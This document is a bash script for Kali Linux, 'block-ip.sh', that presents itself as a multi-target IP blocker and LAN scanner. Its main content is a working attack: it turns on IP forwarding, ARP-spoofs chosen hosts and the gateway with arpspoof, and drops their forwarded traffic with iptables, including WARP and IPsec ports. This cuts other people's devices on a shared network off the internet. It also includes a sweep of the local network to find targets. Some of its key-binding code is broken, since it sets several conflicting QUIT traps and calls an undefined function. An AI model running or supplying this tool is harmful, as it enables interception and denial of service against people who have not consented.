cat > ~/block-ip/block-ip.sh <<'EOF'
#!/bin/bash
# bash, block-ip.sh, Kali Linux, root
# Multi-target network blocker + scanner (TikTok/IG/FB/WA/YT/ML/FF + WARP)

set -e

if [ "$(id -u)" -ne 0 ]; then
    echo -e "\e[31m[!] Run as root: sudo $0\e[0m"
    exit 1
fi

R='\e[31m'; G='\e[32m'; Y='\e[33m'; B='\e[34m'
M='\e[35m'; C='\e[36m'; W='\e[37m'; N='\e[0m'

TARGETS=()
IFACE=""
GW=""

usage() {
cat <<'HELP'
BLOCK-IP — Multi-Target Network Blocker + Scanner

SYNOPSIS
    sudo ./block-ip.sh [OPTION]

OPTIONS
    -h, --help          Show this help and shortcuts
    -l, --list          List currently blocked targets
    -c, --clean         Clean all rules and restore all targets
    -s, --scan          Scan LAN (network analyzer mode)
    -b, --block <IP>    Block a single IP immediately

MENU
    1. Block Target IP(s) — multi-IP loop (IP 1, IP 2, IP 3, ...)
    2. Scan LAN — network analyzer (ARP, vendor, ports, hostname)
    3. Show blocked targets
    4. Show current FORWARD rules
    5. Exit

SHORTCUTS (while blocking)
    Ctrl+C              Stop ALL targets and restore everything
    Ctrl+A              Release (unblock) one target by number
    Ctrl+D              Return to main menu (targets stay blocked)

EXAMPLES
    sudo ./block-ip.sh
    sudo ./block-ip.sh --scan
    sudo ./block-ip.sh --block 192.168.18.201
    sudo ./block-ip.sh --list
    sudo ./block-ip.sh --clean
HELP
}

case "${1:-}" in
    -h|--help) usage; exit 0 ;;
esac

banner() {
  cat <<'BANNER'
╔════════════════════════════════════════════════════════════════════════════╗
║                                                                            ║
║        █████   ██       ████    ████   ██  ██        ██████  █████         ║
║        ██  ██  ██      ██  ██  ██  ██  ██ ██           ██    ██  ██        ║
║        ██  ██  ██      ██  ██  ██      ████            ██    ██  ██        ║
║        █████   ██      ██  ██  ██      ███     ████    ██    █████         ║
║        ██  ██  ██      ██  ██  ██      ████            ██    ██            ║
║        ██  ██  ██      ██  ██  ██  ██  ██ ██           ██    ██            ║
║        █████   ██████   ████    ████   ██  ██        ██████  ██            ║
║                                                                            ║
║   ──────────────────────────────────────────────────────────────────────   ║
║                                                                            ║
║   ███  █   █  ███ █  █ █  █  ███  ██  █   █   ██     ███   ██  ███   ██    ║
║   █  █  █ █    █  █ █  █  █ █    █  █ ██  █  █  █    █  █ █  █ █  █ █  █   ║
║   ███    █     █  ██   ████  ██  ████ █ █ █   ██     ███  ████ ███  ████   ║
║   █  █   █     █  █ █  █  █    █ █  █ █  ██  █  █ █  █ █  █  █ █    █  █   ║
║   ███    █    ███ █  █ █  █ ███  █  █ █   █   ██ █   █  █ █  █ █    █  █   ║
║                                                                            ║
╚════════════════════════════════════════════════════════════════════════════╝
BANNER
}

detect_net() {
    IFACE=$(ip route | awk '/default/ {print $5; exit}')
    GW=$(ip route | awk '/default/ {print $3; exit}')
    [ -z "$IFACE" ] && { echo -e "${R}[!] Default interface not found.${N}"; exit 1; }
    [ -z "$GW" ]    && { echo -e "${R}[!] Gateway not found.${N}"; exit 1; }
}

arpspoof_start() {
    local ip="$1"
    pkill -f "arpspoof.*$ip" 2>/dev/null || true
    arpspoof -i "$IFACE" -t "$ip" "$GW" >/dev/null 2>&1 &
    arpspoof -i "$IFACE" -t "$GW" "$ip" >/dev/null 2>&1 &
}

arpspoof_stop_ip() {
    local ip="$1"
    pkill -f "arpspoof.*$ip" 2>/dev/null || true
}

apply_block_ip() {
    local ip="$1"
    iptables -I FORWARD -s "$ip" -j DROP 2>/dev/null || true
    iptables -I FORWARD -d "$ip" -j DROP 2>/dev/null || true
    iptables -I FORWARD -s "$ip" -p udp --dport 2408 -j DROP 2>/dev/null || true
    iptables -I FORWARD -s "$ip" -p udp --dport 500  -j DROP 2>/dev/null || true
    iptables -I FORWARD -s "$ip" -p udp --dport 4500 -j DROP 2>/dev/null || true
    iptables -I FORWARD -s "$ip" -d 162.159.192.0/24 -j DROP 2>/dev/null || true
    iptables -I FORWARD -s "$ip" -d 162.159.193.0/24 -j DROP 2>/dev/null || true
    arpspoof_start "$ip"
}

remove_block_ip() {
    local ip="$1"
    while iptables -C FORWARD -s "$ip" -j DROP 2>/dev/null; do iptables -D FORWARD -s "$ip" -j DROP; done
    while iptables -C FORWARD -d "$ip" -j DROP 2>/dev/null; do iptables -D FORWARD -d "$ip" -j DROP; done
    while iptables -C FORWARD -s "$ip" -p udp --dport 2408 -j DROP 2>/dev/null; do iptables -D FORWARD -s "$ip" -p udp --dport 2408 -j DROP; done
    while iptables -C FORWARD -s "$ip" -p udp --dport 500 -j DROP 2>/dev/null; do iptables -D FORWARD -s "$ip" -p udp --dport 500 -j DROP; done
    while iptables -C FORWARD -s "$ip" -p udp --dport 4500 -j DROP 2>/dev/null; do iptables -D FORWARD -s "$ip" -p udp --dport 4500 -j DROP; done
    while iptables -C FORWARD -s "$ip" -d 162.159.192.0/24 -j DROP 2>/dev/null; do iptables -D FORWARD -s "$ip" -d 162.159.192.0/24 -j DROP; done
    while iptables -C FORWARD -s "$ip" -d 162.159.193.0/24 -j DROP 2>/dev/null; do iptables -D FORWARD -s "$ip" -d 162.159.193.0/24 -j DROP; done
    arpspoof_stop_ip "$ip"
}

global_cleanup() {
    echo ""
    echo -e "${Y}[*] Cleaning ALL targets...${N}"
    pkill arpspoof 2>/dev/null || true
    iptables -F FORWARD 2>/dev/null || true
    iptables -P FORWARD ACCEPT 2>/dev/null || true
    ip6tables -P FORWARD ACCEPT 2>/dev/null || true
    sysctl -w net.ipv6.conf.all.disable_ipv6=0 >/dev/null 2>&1 || true
    echo -e "${G}[+] All targets restored.${N}"
    exit 0
}

init_engine() {
    iptables -F FORWARD
    iptables -P FORWARD ACCEPT
    ip6tables -P FORWARD DROP 2>/dev/null || true
    sysctl -w net.ipv4.ip_forward=1 >/dev/null
    sysctl -w net.ipv6.conf.all.disable_ipv6=1 >/dev/null
    sysctl -w net.ipv6.conf.default.disable_ipv6=1 >/dev/null
    sysctl -w "net.ipv6.conf.${IFACE}.disable_ipv6=1" >/dev/null 2>&1 || true
}

scan_lan() {
    clear
    banner
    echo ""
    echo -e "${C}╔══════════════════════════════════════════════════════════════════════════╗${N}"
    echo -e "${C}║                    NETWORK ANALYZER — LAN SCAN                           ║${N}"
    echo -e "${C}╚══════════════════════════════════════════════════════════════════════════╝${N}"
    echo ""
    local subnet
    subnet=$(ip -o -f inet addr show "$IFACE" | awk '{print $4}' | cut -d/ -f1 | cut -d. -f1-3)
    [ -z "$subnet" ] && { echo -e "${R}[!] Cannot detect subnet.${N}"; read -rp "Enter..."; return; }

    echo -e "${Y}[*] Scanning $subnet.0/24 on $IFACE ...${N}"
    echo ""

    printf "%-18s %-18s %-12s %-28s %s\n" "IP" "MAC" "VENDOR" "HOSTNAME" "PORTS"
    printf "%-18s %-18s %-12s %-28s %s\n" "------------------" "------------------" "------------" "----------------------------" "------"

    # ARP sweep (fast)
    if command -v arp-scan >/dev/null 2>&1; then
        arp-scan --interface="$IFACE" "$subnet.0/24" 2>/dev/null | awk '/^[0-9]/ {
            printf "%-18s %-18s %-12s %-28s %s\n", $1, $2, $3, "-", "-"
        }'
    else
        # fallback: ip neigh after ping sweep
        for i in $(seq 1 254); do
            ping -c1 -W1 "$subnet.$i" >/dev/null 2>&1 &
        done
        wait
        ip neigh show dev "$IFACE" | awk '{
            ip=$1; mac=$5; state=$6;
            if (state != "FAILED" && mac != "FAILED") {
                printf "%-18s %-18s %-12s %-28s %s\n", ip, mac, "-", "-", "-"
            }
        }'
    fi

    echo ""
    echo -e "${G}[+] Scan done.${N}"
    read -rp "  Press [Enter] to return..." _
}

show_blocked() {
    echo ""
    echo -e "${C}Blocked targets:${N}"
    if [ ${#TARGETS[@]} -eq 0 ]; then
        echo -e "${Y}  (none)${N}"
    else
        local i=1
        for ip in "${TARGETS[@]}"; do
            echo -e "  ${W}$i.${N} ${R}$ip${N}"
            i=$((i+1))
        done
    fi
    echo ""
}

menu_loop() {
    clear
    banner
    echo ""
    echo -e "${C}╔════════════════════════════════════════════════════════════╗${N}"
    echo -e "${C}║                    MAIN MENU                               ║${N}"
    echo -e "${C}╠════════════════════════════════════════════════════════════╣${N}"
    echo -e "${C}║${N}  ${W}1.${N} ${G}Block Target IP(s) — multi-IP loop${N}                    ${C}║${N}"
    echo -e "${C}║${N}  ${W}2.${N} ${G}Scan LAN — network analyzer${N}                            ${C}║${N}"
    echo -e "${C}║${N}  ${W}3.${N} ${G}Show blocked targets${N}                                  ${C}║${N}"
    echo -e "${C}║${N}  ${W}4.${N} ${G}Show current FORWARD rules${N}                            ${C}║${N}"
    echo -e "${C}║${N}  ${W}5.${N} ${R}Exit${N}                                                    ${C}║${N}"
    echo -e "${C}║${N}  ${W}0.${N} ${Y}Help / shortcuts${N}                                      ${C}║${N}"
    echo -e "${C}╚════════════════════════════════════════════════════════════╝${N}"
    echo ""
    read -rp "  Select option [0-5]: " OPT

    case "$OPT" in
        1)
            echo ""
            echo -e "${Y}  WARNING:${N} Targets will be fully isolated from internet."
            echo -e "${Y}  Ctrl+C = stop ALL   |   Ctrl+A = release one   |   Ctrl+D = back to menu${N}"
            echo ""
            read -rp "  Press [Enter] to continue..." _
            block_loop
            menu_loop
            ;;
        2)
            scan_lan
            menu_loop
            ;;
        3)
            show_blocked
            read -rp "  Press [Enter] to return..." _
            menu_loop
            ;;
        4)
            echo ""
            iptables -L FORWARD -n -v --line-numbers
            echo ""
            read -rp "  Press [Enter] to return..." _
            menu_loop
            ;;
        5)
            echo -e "${G}Bye.${N}"
            exit 0
            ;;
        0)
            clear
            usage
            echo ""
            read -rp "  Press [Enter] to return..." _
            menu_loop
            ;;
        *)
            echo -e "${R}[!] Invalid option.${N}"
            sleep 1
            menu_loop
            ;;
    esac
}

block_loop() {
    trap global_cleanup INT
    trap 'release_one' QUIT   # Ctrl+D -> back to menu
    trap 'echo ""; show_blocked; read -rp "  Enter number to release: " N; idx=$((N-1)); if [ -n "${TARGETS[$idx]}" ]; then ip="${TARGETS[$idx]}"; remove_block_ip "$ip"; unset "TARGETS[$idx]"; TARGETS=("${TARGETS[@]}"); echo -e "${G}[+] Released $ip${N}"; else echo -e "${R}[!] Invalid number.${N}"; fi' QUIT
    trap 'echo ""; echo -e "${Y}Release mode:${N}"; show_blocked; read -rp "  Enter number to release: " N; idx=$((N-1)); if [ -n "${TARGETS[$idx]}" ]; then ip="${TARGETS[$idx]}"; remove_block_ip "$ip"; unset "TARGETS[$idx]"; TARGETS=("${TARGETS[@]}"); echo -e "${G}[+] Released $ip${N}"; else echo -e "${R}[!] Invalid number.${N}"; fi' QUIT

    local n=1
    while true; do
        read -rp "Input IP $n: " ip
        [ -z "$ip" ] && { echo -e "${R}[!] IP is empty.${N}"; continue; }
        if [[ ! "$ip" =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]]; then
            echo -e "${R}[!] Invalid IP format.${N}"
            continue
        fi
        apply_block_ip "$ip"
        TARGETS+=("$ip")
        echo -e "${G}[+] $ip BLOCKED (all apps + WARP). Total: ${#TARGETS[@]}${N}"
        echo -e "${Y}    Ctrl+C = stop ALL | Ctrl+A = release one | Ctrl+D = back to menu${N}"
        echo ""
        n=$((n+1))
    done
}

# --- special flags ---
if [ "${1:-}" = "--list" ]; then
    iptables -L FORWARD -n -v --line-numbers
    exit 0
fi
if [ "${1:-}" = "--clean" ]; then
    global_cleanup
fi
if [ "${1:-}" = "--scan" ]; then
    detect_net
    scan_lan
    exit 0
fi
if [ "${1:-}" = "--block" ]; then
    detect_net
    IP="${2:-}"
    [ -z "$IP" ] && { echo -e "${R}[!] Usage: --block <IP>${N}"; exit 1; }
    init_engine
    apply_block_ip "$IP"
    echo -e "${G}[+] $IP BLOCKED. Ctrl+C to restore.${N}"
    trap global_cleanup INT
    while true; do sleep 1; done
fi

detect_net
menu_loop
EOF
